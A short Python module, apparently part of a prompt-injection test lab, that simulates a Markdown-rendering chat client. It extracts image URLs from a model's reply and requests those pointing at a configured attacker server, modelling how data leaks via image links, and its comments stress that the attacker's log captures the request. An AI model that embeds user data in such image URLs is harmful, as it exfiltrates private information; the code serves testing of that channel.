"""Simula un cliente de chat que muestra Markdown: descarga las imágenes de la respuesta (A6)."""
import re
import urllib.request
from urllib.parse import quote

from app import config

# como CommonMark: URL sin espacios, con paréntesis equilibrados y título opcional
_IMAGEN = re.compile(r"""!\[[^\]]*\]\(\s*<?((?:[^()\s<>]|\([^()\s]*\))+)>?(?:\s+["'][^"']*["'])?\s*\)""")
_abridor = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def urls_imagen(texto: str) -> list[str]:
    return _IMAGEN.findall(texto)


def renderizar(texto: str) -> list[str]:
    """Pide solo las imágenes del servidor del atacante (nunca sale del equipo)."""
    pedidas = []
    for url in urls_imagen(texto):
        if not url.startswith(config.URL_ATACANTE + "/"):
            continue
        pedidas.append(url)
        try:  # como un navegador, codifica los caracteres no ASCII
            _abridor.open(quote(url, safe=":/?&=%#+,;@"), timeout=5).close()
        except (OSError, ValueError):
            pass  # un 404 también queda en el registro del atacante, que es lo que importa
    return pedidas
